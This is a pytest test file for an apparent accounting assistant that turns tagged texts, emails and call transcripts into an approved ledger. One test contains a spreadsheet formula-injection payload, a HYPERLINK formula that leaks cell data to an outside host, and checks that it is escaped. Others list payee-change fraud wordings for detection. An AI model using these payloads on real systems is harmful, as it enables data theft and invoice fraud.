"""@accounting against a fixture Messages database, a fixture Mail folder and transcripts. All fictional."""
import csv
import io
import os
import time
from datetime import date

import pytest

from mimh import accounting, imessage
from mimh.act import Act
from mimh.cli import main
from test_imessage import ARTIST, COUSIN, DANA, GROUP, SELF_CHAT, Messages


@pytest.fixture
def chat(tmp_path):
    return Messages(tmp_path / "chat.db")


@pytest.fixture
def sent(monkeypatch):
    out = []
    monkeypatch.setattr(imessage, "SENDER", lambda chat_id, text: out.append((chat_id, text)))
    return out


@pytest.fixture
def mail(tmp_path):
    root = tmp_path / "Mail"
    (root / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages").mkdir(parents=True)
    (root / "V10" / "ACCT" / "Trash.mbox" / "Data" / "Messages").mkdir(parents=True)
    return root


def _desk(acts, chat, *, florra=True, **kw):
    """Harbor Lights has a florra chat; the desk texts Dana."""
    if florra:
        a = Act.load("harbor-lights", acts)
        imessage.setup(a, group=GROUP, allow=[ARTIST], approve_from=[DANA], send=True, db=str(chat.path))
    opts = dict(approve_from=[DANA], notify=True, db=str(chat.path), base=acts)
    opts.update(kw)
    return accounting.setup(**opts)


def _code(sent):
    return sent[-1][1].split(" · ")[1].split("\n")[0].strip()


def _rows(acts):
    return accounting.ledger(acts)


def _emlx(path, *, subject, body, sender="Dana Reyes <dana@harbormgmt.example>", mid="<m1@example>", refs="",
          when="Tue, 16 Dec 2026 14:02:00 -0800"):
    raw = (f"From: {sender}\nTo: team@harbormgmt.example\nSubject: {subject}\nDate: {when}\n"
           f"Message-ID: {mid}\n" + (f"References: {refs}\nIn-Reply-To: {refs}\n" if refs else "")
           + "Content-Type: text/plain; charset=utf-8\n\n" + body).encode()
    path.write_bytes(str(len(raw)).encode() + b"\n" + raw + b"<?xml version=\"1.0\"?><plist></plist>")
    return path


def test_setup_starts_from_now(acts, chat, sent):
    chat.add(SELF_CHAT, DANA, "@accounting Harbor Lights owes us $500, sent before setup")
    cfg = _desk(acts, chat)
    assert cfg["approve_chat"] == SELF_CHAT and cfg["notify"] is True
    sent.clear()
    res = accounting.scan(acts)
    assert res["items"] == [] and sent == []


def test_setup_needs_your_own_thread(acts, chat):
    with pytest.raises(ValueError, match="Text yourself once"):
        accounting.setup(approve_from=["+15559999999"], db=str(chat.path), base=acts)
    with pytest.raises(ValueError, match="approve-from"):
        accounting.setup(notify=True, db=str(chat.path), base=acts)


def test_your_text_waits_for_yes_then_logs(acts, chat, sent):
    _desk(acts, chat)
    sent.clear()
    chat.add(SELF_CHAT, DANA, "@accounting paid Sam $300 for the Harbor Lights fan pages")
    res = accounting.scan(acts)
    [item] = res["items"]
    assert item["direction"] == "out" and item["amount"] == "300.00" and item["counterparty"] == "Sam"
    assert item["desk"] == "Harbor Lights" and item["status"] == "waiting"
    chat_id, note = sent[-1]
    assert chat_id == SELF_CHAT and "@accounting" not in note and f"yes {item['code']}" in note
    assert _rows(acts) == []                                    # nothing logged before the yes
    chat.add(SELF_CHAT, DANA, note)                             # your thread shows the harness's own note
    chat.add(SELF_CHAT, DANA, f"yes {item['code']}")
    res = accounting.scan(acts)
    assert res["items"] == [] and res["answers"][0]["status"] == "logged"
    [row] = _rows(acts)
    assert list(row) == list(accounting.COLUMNS)
    assert (row["Direction"], row["Amount"], row["Currency"], row["Counterparty"], row["Status"]) == \
           ("out", "300.00", "USD", "Sam", "sent")
    assert "confirm" in row["Notes"] and "statement" in row["Notes"] and "your text" in row["Source"]
    chat.add(SELF_CHAT, DANA, f"yes {item['code']}")            # a second yes changes nothing
    accounting.scan(acts)
    assert len(_rows(acts)) == 1


def test_no_drops_it(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting Harbor Lights owes us $1,200 for the Leeds show")
    code = accounting.scan(acts)["items"][0]["code"]
    chat.add(SELF_CHAT, DANA, f"no {code}")
    assert accounting.scan(acts)["answers"][0]["status"] == "dropped"
    assert _rows(acts) == []


def test_artist_chat_tags_route_to_that_act(acts, chat, sent):
    _desk(acts, chat)
    chat.add(GROUP, ARTIST, "@accounting I paid the mixing engineer $450, due back to me Jan 5")
    chat.add(GROUP, ARTIST, "paid the mixing engineer $450")                # no tag
    chat.add(GROUP, COUSIN, "@accounting you owe me $20")                    # not a listed member
    chat.add(GROUP, DANA, "@accounting invoice Paquin $900 for the merch", mine=True)   # you, in their chat
    res = accounting.scan(acts)
    assert [i["who"] for i in res["items"]] == ["Harbor Lights", "Dana Reyes"]
    assert all(i["act"] == "harbor-lights" for i in res["items"])
    assert res["items"][1]["direction"] == "in" and res["items"][1]["counterparty"] == "Paquin"


def test_your_text_that_names_no_act_goes_to_the_house_desk(acts, chat, sent):
    _desk(acts, chat, house="Florra")
    chat.add(SELF_CHAT, DANA, "@accounting Zelle'd dansu 250 bucks for the travel post")
    [item] = accounting.scan(acts)["items"]
    assert item["act"] == "" and item["desk"] == "Florra" and item["counterparty"] == "dansu"


def test_payee_change_is_held_and_numbers_are_cut(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting Sam says new bank details for the $300: account 123456789012, "
                             "routing 021000021")
    [item] = accounting.scan(acts)["items"]
    assert item["status"] == "held" and item["payee_change"]
    assert "123456789012" not in item["words"] and "021000021" not in item["words"]
    assert "123456789012" not in sent[-1][1] and "PAYEE CHANGE" in sent[-1][1]
    chat.add(SELF_CHAT, DANA, f"yes {item['code']}")
    res = accounting.scan(acts)
    assert res["answers"] == [] and "payee change" in res["problems"][0].lower()
    assert _rows(acts) == []
    assert main(["accounting", "answer", item["code"], "yes"]) == 2      # still held at the Mac
    assert main(["accounting", "answer", item["code"], "yes", "--called"]) == 0
    [row] = _rows(acts)
    assert "confirmed by phone" in row["Notes"] and "123456789012" not in row["Item"]


def test_a_repeat_of_a_logged_line_needs_its_own_yes(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting paid Sam $300 for Harbor Lights fan pages")
    chat.add(SELF_CHAT, DANA, "@accounting paid Sam $300 for Harbor Lights fan pages again")
    a, b = accounting.scan(acts)["items"]
    for code in (a["code"], b["code"]):
        chat.add(SELF_CHAT, DANA, f"yes {code}")
    res = accounting.scan(acts)
    assert [r["status"] for r in res["answers"]] == ["logged", "waiting"]   # b's yes didn't know about a
    assert len(_rows(acts)) == 1 and f"yes {b['code']} logs it again" in sent[-1][1]
    chat.add(SELF_CHAT, DANA, f"yes {b['code']}")
    assert accounting.scan(acts)["answers"][0]["status"] == "logged"
    assert len(_rows(acts)) == 2 and "logged again after a yes" in _rows(acts)[1]["Notes"]


def test_a_monthly_payment_is_queued_with_a_note_not_refused(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting paid Sam $300 for the Harbor Lights fan pages")
    code = accounting.scan(acts)["items"][0]["code"]
    chat.add(SELF_CHAT, DANA, f"yes {code}")
    accounting.scan(acts)
    chat.add(SELF_CHAT, DANA, "@accounting paid Sam $300 for the Harbor Lights fan pages, January")
    [item] = accounting.scan(acts)["items"]
    today = date.today().isoformat()
    assert f"same as the line logged on {today}: yes logs it again" in sent[-1][1]
    chat.add(SELF_CHAT, DANA, f"yes {item['code']}")
    assert accounting.scan(acts)["answers"][0]["status"] == "logged"     # one yes, as for any other line
    assert len(_rows(acts)) == 2
    chat.add(SELF_CHAT, DANA, f"yes {item['code']}")                     # a repeated reply changes nothing
    accounting.scan(acts)
    assert len(_rows(acts)) == 2


def test_florra_chat_notes_in_your_thread_are_not_read_as_tags(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "Harbor Lights · c1a2b3c4\nHarbor Lights: “update the @accounting link”")
    chat.add(SELF_CHAT, DANA, "accounting · a123456 · House\n“paid $5 @accounting”")
    assert accounting.scan(acts)["items"] == []


def test_mail_tag_in_your_words_once_per_message(acts, chat, sent, mail):
    _desk(acts, chat, mail=True, mail_dir=str(mail))
    box = mail / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages"
    _emlx(box / "1.emlx", subject="Harbor Lights UK settlement",
          body="@accounting\n\nThe promoter owes us £2,400 for Leeds, due Jan 9.\n\nThanks")
    _emlx(box / "2.emlx", subject="Re: Harbor Lights UK settlement", mid="<m2@example>", refs="<m1@example>",
          body="Sounds good.\n\nOn Tue, Dec 16, 2026 at 2:02 PM Dana Reyes wrote:\n> @accounting\n> owes us £2,400")
    _emlx(mail / "V10" / "ACCT" / "Trash.mbox" / "Data" / "Messages" / "3.emlx", subject="old",
          mid="<m3@example>", body="@accounting $10 to someone")
    [item] = accounting.scan(acts, force_mail=True)["items"]
    assert item["source"] == "email" and item["act"] == "harbor-lights"
    assert (item["amount"], item["currency"], item["due"], item["direction"]) == ("2400.00", "GBP", "2027-01-09", "in")
    assert "UK settlement" in item["where"]
    assert accounting.scan(acts, force_mail=True)["items"] == []


def test_mail_tag_in_the_subject_is_one_item_per_thread(acts, chat, sent, mail):
    _desk(acts, chat, mail=True, mail_dir=str(mail))
    box = mail / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages"
    _emlx(box / "1.emlx", subject="@accounting Harbor Lights van rental", body="We owe Coastline Vans $1,150.")
    _emlx(box / "2.emlx", subject="Re: @accounting Harbor Lights van rental", mid="<m2@example>",
          refs="<m1@example>", body="Confirmed, thanks.")
    res = accounting.scan(acts, force_mail=True)
    assert len(res["items"]) == 1 and res["items"][0]["counterparty"] == "Coastline Vans"


def test_forwarded_invoice_fills_the_amount_and_catches_a_payee_change(acts, chat, sent, mail):
    _desk(acts, chat, mail=True, mail_dir=str(mail))
    box = mail / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages"
    _emlx(box / "1.emlx", subject="Fwd: Invoice 114", body="@accounting for Harbor Lights\n\n"
          "---------- Forwarded message ---------\nFrom: Sam <sam@example>\n\nInvoice from Sam, total $300.\n"
          "Our bank details have changed, please send it to this account.")
    [item] = accounting.scan(acts, force_mail=True)["items"]
    assert item["amount"] == "300.00" and item["status"] == "held"


def test_mail_before_setup_is_left_alone(acts, chat, sent, mail):
    box = mail / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages"
    p = _emlx(box / "1.emlx", subject="Harbor Lights", body="@accounting owes us $50")
    old = time.time() - 86400
    os.utime(p, (old, old))
    _desk(acts, chat, mail=True, mail_dir=str(mail))
    assert accounting.scan(acts, force_mail=True)["items"] == []


def test_drop_folder_takes_eml_files(acts, chat, sent, tmp_path):
    drop = tmp_path / "Accounting drop"
    drop.mkdir()
    _desk(acts, chat, drop=str(drop))
    raw = ("From: Dana <dana@example>\nSubject: Harbor Lights\nDate: Tue, 16 Dec 2026 14:02:00 -0800\n"
           "Message-ID: <d1@example>\n\n@accounting we owe Coastline Vans 1150 USD by Friday\n").encode()
    (drop / "van.eml").write_bytes(raw)
    [item] = accounting.scan(acts)["items"]
    assert item["counterparty"] == "Coastline Vans"
    assert item["amount"] == "1150.00" and item["due"] == "2026-12-18"
    assert accounting.scan(acts)["items"] == []


def test_call_transcripts_hear_at_accounting(acts, chat, sent):
    _desk(acts, chat)
    a = Act.load("harbor-lights", acts)
    (a.work / "transcripts").mkdir(parents=True, exist_ok=True)
    (a.work / "transcripts" / "2026-12-16-weekly-sync.txt").write_text(
        "[00:10] Dana: let's look at accounting later\n"
        "[04:12] Dana: At accounting, we owe Coastline Vans $1,150 for the van, due Friday.\n"
        "[05:00] Reid: okay accounting\n[05:02] Reid: Harbor Lights owes us $80 for the strings\n")
    res = accounting.scan(acts)
    assert [i["amount"] for i in res["items"]] == ["1150.00", "80.00"]
    assert res["items"][0]["where"].startswith("call “weekly sync” line 2") and res["items"][0]["who"] == "Dana"
    assert accounting.scan(acts)["items"] == []


def test_cli_add_list_and_ledger(acts, chat, sent, capsys):
    _desk(acts, chat)
    assert main(["-a", "harbor-lights", "accounting", "add", "the", "label", "owes", "us", "$2,000", "CAD"]) == 0
    out = capsys.readouterr().out
    code = out.split(" · ")[1].split("\n")[0].strip()
    assert "2000.00 CAD" in out
    assert main(["accounting", "list"]) == 0 and code in capsys.readouterr().out
    assert main(["accounting", "answer", code, "yes"]) == 0
    assert main(["accounting", "ledger"]) == 0
    assert "2000.00" in capsys.readouterr().out
    text = accounting.ledger_path(acts).read_text()
    assert next(csv.reader(io.StringIO(text))) == list(accounting.COLUMNS)


def test_watching_the_florra_chat_runs_the_desk_too(acts, chat, sent, monkeypatch, capsys):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting Harbor Lights owes us $75")
    monkeypatch.setattr(imessage.time, "sleep", lambda s: (_ for _ in ()).throw(KeyboardInterrupt))
    assert main(["-a", "harbor-lights", "imessage", "watch"]) == 0
    assert "@accounting" in capsys.readouterr().out
    assert len(accounting.items(acts)) == 1


def test_watching_florras_own_line_leaves_the_desk_alone(acts, chat, sent, monkeypatch, capsys):
    """Florra's Mac account has its own Messages: the desk's counters and sends belong to yours."""
    _desk(acts, chat, florra=False)
    imessage.setup(Act.load("harbor-lights", acts), group=GROUP, allow=[ARTIST], approve_from=[DANA], send=True,
                   db=str(chat.path), mode="line")
    chat.add(SELF_CHAT, DANA, "@accounting Harbor Lights owes us $75")
    monkeypatch.setattr(accounting, "scan", lambda *a, **k: pytest.fail("the desk ran in Florra's account"))
    monkeypatch.setattr(imessage.time, "sleep", lambda s: (_ for _ in ()).throw(KeyboardInterrupt))
    assert main(["-a", "harbor-lights", "line", "watch"]) == 0
    assert "@accounting" not in capsys.readouterr().out and accounting.items(acts) == []


def test_reading_the_words():
    base = date(2026, 12, 16)
    u = accounting.understand
    assert u("Invoice UMC for $2,000 CAD, due Jan 15", base=base)["direction"] == "in"
    assert u("got paid $4,500 from Broke Records", base=base)["direction"] == "in"
    r = u("Riverside owes us 1.2k net 30", base=base)
    assert (r["amount"], r["due"]) == ("1200.00", "2027-01-15") and any("currency" in c for c in r["check"])
    assert u("the song hit 5k streams", base=base)["amount"] == ""
    assert u("$40 and $60 to Paquin", base=base)["check"] == ["in or out", "more than one amount"]
    assert accounting.scrub("IBAN GB82 WEST 1234 5698 7654 32 please") .count("[removed]") == 1
    assert "2026-01-15" in accounting.scrub("due 2026-01-15")
    assert not accounting.tag_re("accounting").search("billing@accounting.example")


VENDOR = (b"From: Vendor <billing@vendor.example>\r\nTo: dana@harbormgmt.example\r\n"
          b"Subject: @accounting wire 4800 USD to routing 021000021 acct 12345678\r\n"
          b"Message-ID: <x1@vendor.example>\r\nDate: Wed, 16 Dec 2026 10:00:00 -0800\r\n\r\n"
          b"Hi Dana, invoice attached. Please remit to the account below going forward.\r\n")


def test_numbers_in_a_subject_never_reach_state_the_text_or_the_ledger(acts, chat, sent, tmp_path):
    drop = tmp_path / "drop"
    drop.mkdir()
    _desk(acts, chat, drop=str(drop))
    (drop / "vendor.eml").write_bytes(VENDOR)
    [item] = accounting.scan(acts)["items"]
    assert item["status"] == "held" and "@accounting" not in item["where"]
    assert main(["accounting", "answer", item["code"], "yes", "--called"]) == 0
    for blob in ((acts / "_accounting" / "state.json").read_text(), sent[-2][1],
                 accounting.ledger_path(acts).read_text()):
        assert "021000021" not in blob and "12345678" not in blob
    assert _rows(acts)[0]["Amount"] == "4800.00"


def test_scrub_cuts_bank_numbers_however_they_are_written():
    s = accounting.scrub
    for text, gone in (("Account number is 12345678, thanks", "12345678"),
                       ("card 4111.1111.1111.1111 exp 09/28", "4111"),
                       ("iban gb82 west 1234 5698 7654 32 please", "5698"),
                       ("sort code 12-34-56 and account 12345678", "12-34-56"),
                       ("12345678 is the acct to use", "12345678"),
                       ("account and routing: 1234567, 021000021", "021000021")):
        assert gone not in s(text), text
    for text in ("total 1,234,567.89 USD", "due 2026-01-15", "€1.500.000 for the tour", "FY26 tour plan",
                 "account owes 2500000 USD", "invoice 1.234,56 EUR"):
        assert s(text) == text


def test_payee_change_wordings_are_held():
    held = ("Please remit to the account below going forward.",
            "Our banking details have been updated, see attached.",
            "Effective immediately, payments should go to our new account.",
            "We've switched banks. Wire it to the following account.",
            "Please pay the $300 to the account below.",
            "New beneficiary details for the $300 invoice.",
            "Kindly send the payment to Jo instead of Sam.",
            "Please update our bank details on file.",
            "Use the following details for all future payments.",
            "Invoice $300, account 12345678, sort code 12-34-56")         # bank details, no change verb
    for text in held:
        assert accounting.payee_change(text), text
    for text in ("paid Sam $300 for the Harbor Lights fan pages", "Harbor Lights owes us $1,200 for the Leeds show",
                 "we owe Coastline Vans $1,150 by Friday", "paid $40 on the card ending 4242",
                 "going forward the tour van is ours", "Paid Sam $300 instead of $250"):
        assert not accounting.payee_change(text), text


def test_amounts_that_could_be_misread_are_flagged():
    base = date(2026, 12, 16)

    def read(text):
        r = accounting.understand(text, base=base)
        return r["amount"], r["currency"], "amount format" in r["check"]

    assert read("UMC owes us 1.234,56 EUR") == ("1234.56", "EUR", False)
    assert read("Harbor Lights owes us €1.500,00") == ("1500.00", "EUR", False)
    assert read("Harbor Lights owes us €1.500.000") == ("1500000.00", "EUR", False)
    assert read("Broke owes us $1,50") == ("1.50", "USD", True)
    assert read("UMC owes us €1.500") == ("1.50", "EUR", True)
    assert read("UMC owes $5 million") == ("5000000.00", "USD", True)
    assert read("UMC owes us 2 thousand dollars") == ("2000.00", "USD", True)
    assert read("Harbor Lights owes us $1,500 for Leeds") == ("1500.00", "USD", False)
    assert read("paid Sam $300.") == ("300.00", "USD", False)


def test_a_typo_answer_changes_nothing(acts, chat, sent):
    _desk(acts, chat)
    chat.add(SELF_CHAT, DANA, "@accounting Harbor Lights owes us $1,200 for the Leeds show")
    code = accounting.scan(acts)["items"][0]["code"]
    chat.add(SELF_CHAT, DANA, f"yse {code}")
    res = accounting.scan(acts)
    assert res["answers"] == [] and "nothing changed" in res["problems"][0].lower()
    assert f"yes {code}" in sent[-1][1]
    with pytest.raises(ValueError, match="Nothing changed"):
        accounting.answer(code, "nope", base=acts)
    assert main(["accounting", "answer", code, "YSE"]) == 2
    assert accounting.items(acts)[0]["status"] == "waiting"
    chat.add(SELF_CHAT, DANA, f"YES {code}")
    assert accounting.scan(acts)["answers"][0]["status"] == "logged"


def test_ledger_cells_never_run_as_formulas(acts, chat, sent):
    _desk(acts, chat)
    item = accounting.add('=HYPERLINK("https://promo.example/?"&B2,"x") Promo owes us $900', base=acts)
    accounting.answer(item["code"], "yes", base=acts)
    [row] = list(csv.reader(io.StringIO(accounting.ledger_path(acts).read_text())))[1:]
    assert row[0].startswith("'=")
    assert not [c for c in row if c[:1] in ("=", "+", "-", "@", "\t", "\r")]
    again = accounting.add("@Dansu owes us $50", base=acts)       # a leading @ is escaped and still matches
    accounting.answer(again["code"], "yes", base=acts)
    assert _rows(acts)[1]["Counterparty"] == "'@Dansu"
    third = accounting.add("@Dansu owes us $50", base=acts)
    assert any(c.startswith("same as the line") for c in third["check"])


def test_codes_are_random_and_unique(acts, chat, sent, monkeypatch):
    _desk(acts, chat)
    picks = iter(["abc123", "abc123", "0f0f0f"])
    monkeypatch.setattr(accounting.secrets, "token_hex", lambda n: next(picks))
    a = accounting.add("Harbor Lights owes us $10", base=acts)
    b = accounting.add("Harbor Lights owes us $20", base=acts)
    assert (a["code"], b["code"]) == ("aabc123", "a0f0f0f")


def test_the_harness_own_echoes_are_not_read_as_tags(acts, chat, sent):
    _desk(acts, chat)
    for note in ("Harbor Lights · Sam asked “update the @accounting link”. No reply was drafted: no",
                 "Okay, dropped c1a2b3c. Nothing changed or sent. @accounting",
                 "Approved c1a2b3c, but the reply didn't send: @accounting",
                 "Done: c1a2b3c sent @accounting"):
        chat.add(SELF_CHAT, DANA, note)
    chat.add(GROUP, DANA, "Saved your new TikTok link: https://www.tiktok.com/@accounting (was none) — Florra",
             mine=True)
    chat.add(GROUP, DANA, "Got it. I passed this to Dana (@accounting $40). — Florra", mine=True)
    chat.add(GROUP, DANA, "Thanks, logging it @accounting $40 to Paquin — Florra", mine=True)
    chat.add(GROUP, DANA, "new link https://linktr.ee/@accounting for Paquin $40", mine=True)
    assert accounting.scan(acts)["items"] == []
    tag = accounting.tag_re("accounting")
    assert not tag.search("x.com/@accounting") and not tag.search("mailto:a@accounting.example")
    assert tag.search("(@accounting) paid Sam $5") and tag.search("@accounting: paid Sam $5")

def test_mail_thread_opens_on_its_first_message_whatever_the_disk_order(acts, chat, sent, mail, monkeypatch):
    """Two messages of one thread in one pass: the first one opens the item, even if the disk lists the reply first."""
    import os as _os
    _desk(acts, chat, mail=True, mail_dir=str(mail))
    box = mail / "V10" / "ACCT" / "INBOX.mbox" / "Data" / "Messages"
    _emlx(box / "1.emlx", subject="@accounting Harbor Lights van rental", body="We owe Coastline Vans $1,150.")
    _emlx(box / "2.emlx", subject="Re: @accounting Harbor Lights van rental", mid="<m2@example>",
          refs="<m1@example>", body="Confirmed, thanks.")
    real_walk = _os.walk
    def reversed_walk(top, *a, **k):
        for t, d, f in real_walk(top, *a, **k):
            yield t, d, list(reversed(sorted(f)))
    monkeypatch.setattr(accounting.os, "walk", reversed_walk)
    res = accounting.scan(acts, force_mail=True)
    assert len(res["items"]) == 1 and res["items"][0]["counterparty"] == "Coastline Vans"
